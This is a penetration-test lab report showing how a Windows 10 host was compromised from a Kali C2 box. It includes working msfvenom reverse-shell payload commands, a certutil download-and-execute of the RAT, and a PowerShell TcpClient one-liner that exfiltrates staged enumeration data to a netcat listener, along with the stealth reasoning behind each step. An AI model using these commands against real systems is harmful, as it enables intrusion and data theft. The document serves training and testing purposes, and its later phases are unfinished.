# Penetration Test Report

**Date:** December 9, 2026  
**Tester:** Aoife  
**Target Host:** 10.0.17.59 (DESKTOP-64LA2VE)  
**Attacker (C2):** 10.0.17.42 (Kali)  
**Objective:** Simulate initial access, reconnaissance, non-standard data exfiltration, and local privilege escalation.

---

## Phase 0: RAT Development

**Commands used:**

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.42 LPORT=12443 -f exe -o /tmp/rat1.exe
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.42 LPORT=12555 -f exe -o /tmp/rat2.exe
```

**Listener setup:**

```bash
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.42
set LPORT 12443
run -j
```

**Parameter Justifications:**
- `LHOST=10.0.17.42` matches the Kali attack machine so the callback reaches the handler.
- High ports (12443 / 12555) were selected for stealth and to avoid common port filtering.
- `reverse_https` allows the traffic to blend with normal encrypted web traffic.
- x64 payload matches the target system architecture.

**Screenshots:**
- `01_msfvenom_payloads.png` — msfvenom output for both payloads
- `02_handler_started.png` — Handler started successfully

---

## Phase 1: Initial Access

**Vector:** Darknet Credential Simulation (Option B)  
**Premise:** Valid credentials for the user `champuser` were obtained from a simulated darknet database breach and used to authenticate via RDP. Once on the host, the RAT was downloaded and executed using native CLI tools.

**Commands executed on target:**

```cmd
certutil -urlcache -split -f http://10.0.17.42/rat1.exe %TEMP%\rat1.exe
%TEMP%\rat1.exe
```

**Session verification:**

```bash
sessions -i 1
getuid
sysinfo
```

**Result:** Meterpreter session established as `DESKTOP-64LA2VE\champuser` (standard user).

**Screenshots:**
- `03_certutil_download.png` — certutil download success

<img width="586" height="331" alt="4-2" src="https://github.com/user-attachments/assets/c2335f1a-4689-405b-8298-a8849488c482" />

- `04_session_opened.png` — Meterpreter session opened

<img width="498" height="141" alt="4-3" src="https://github.com/user-attachments/assets/0f959db6-c079-4e81-8d16-8597ef9415c3" />

- `05_getuid_champuser.png` — getuid showing champuser and sysinfo output

<img width="511" height="176" alt="5" src="https://github.com/user-attachments/assets/fdde3f0e-aea1-4e14-b529-8452b8eb77f2" />


---

## Phase 2: Host Enumeration and Data Staging

**Meterpreter modules used:**

| Module / Command                                   | Key Findings                                      |
|----------------------------------------------------|---------------------------------------------------|
| sysinfo                                            | Windows 10 1809 (Build 17763), x64                |
| getuid                                             | DESKTOP-64LA2VE\champuser                         |
| getprivs                                           | Only basic privileges present                     |
| ps                                                 | Full process list                                 |
| ipconfig                                           | IP 10.0.17.59/24                                  |
| run post/multi/recon/local_exploit_suggester       | Multiple local privilege escalation candidates identified |

**Custom Enumeration Script:**  
A batch script (`enum.bat`) was created and executed to collect the required host information (current user/groups/privileges, processes, network connections, services, local users/groups, administrators, network configuration, firewall policy, ARP table, SMB sessions, and system information). Output was saved to `enum_results.txt` (116,775 bytes).

**Compression / Staging:**

```cmd
tar -a -cf enum_data.zip enum_results.txt
```

**Screenshots:**
- `07_ps_output.png` — ps output

<img width="514" height="490" alt="6-1" src="https://github.com/user-attachments/assets/8c8f8df3-8c3b-4dc5-a2b0-2adc5e2aa583" />


- `08_ipconfig.png` — ipconfig

<img width="501" height="243" alt="6-2" src="https://github.com/user-attachments/assets/b70149a1-c9e5-4165-9505-526a493e3242" />


- `09_local_exploit_suggester.png` — local_exploit_suggester results

<img width="504" height="475" alt="6-3" src="https://github.com/user-attachments/assets/a4e36f7b-505c-4025-aa9f-2a8def94ae83" />


- `10_getprivs.png` — getprivs

<img width="498" height="172" alt="7" src="https://github.com/user-attachments/assets/df33f011-e3eb-46dc-a236-679303359e4c" />


- `11_enum_results_created.png` — enum_results.txt created (dir)

<img width="472" height="346" alt="9" src="https://github.com/user-attachments/assets/4374d6a5-8fd1-4ce7-b475-18131b668dab" />



- `12_enum_data_zip.png` — enum_data.zip created

<img width="507" height="198" alt="10" src="https://github.com/user-attachments/assets/9523e0a4-1a15-492a-be4c-710fa429bd30" />


---

## Phase 3: Non-Standard Data Exfiltration

**Method:** Raw TCP transfer using PowerShell `TcpClient` on the target and `netcat` listener on the C2 server (port 13337).

**Justification:**  
This method avoids HTTP/HTTPS entirely, bypassing web proxies, URL filters, and common HTTP-based detection rules. The traffic appears as generic TCP on a high port.

**Detection Opportunities:**  
- Outbound connection to an uncommon high port  
- Large data transfer over non-standard protocol  
- Lack of expected application-layer protocol (HTTP, SMB, etc.)

**Commands:**

Kali listener:
```bash
nc -lvnp 13337 > enum_data.zip
```

Windows transfer:
```cmd
powershell -Command "$c=New-Object Net.Sockets.TcpClient('10.0.17.42',13337);$s=$c.GetStream();$f=[IO.File]::ReadAllBytes('enum_data.zip');$s.Write($f,0,$f.Length);$s.Close();$c.Close()"
```

**Verification on C2:**

```bash
ls -l enum_data.zip
unzip -l enum_data.zip
unzip enum_data.zip
head -50 enum_results.txt
```

File integrity confirmed (size matched, contents readable).

**Screenshots:**
- `13_nc_listener.png` — nc listener receiving the connection

<img width="473" height="109" alt="11-2" src="https://github.com/user-attachments/assets/c3645b90-3d7c-43da-9d16-77b5c3f3dc2c" />


- `14_ls_enum_data.png` — ls -l showing correct file size



- `15_unzip_and_content.png` — unzip listing and sample of extracted content

<img width="489" height="409" alt="12" src="https://github.com/user-attachments/assets/089d8fc6-a6fc-4a71-8b18-54efd75939fa" />


---

## Phase 4: Local Privilege Escalation

*(To be completed)*

---

## Phase 5: Log Analysis and Detection Evasion Review

*(To be completed)*

---

## Recommendations

*(To be completed after Phase 4 & 5)*
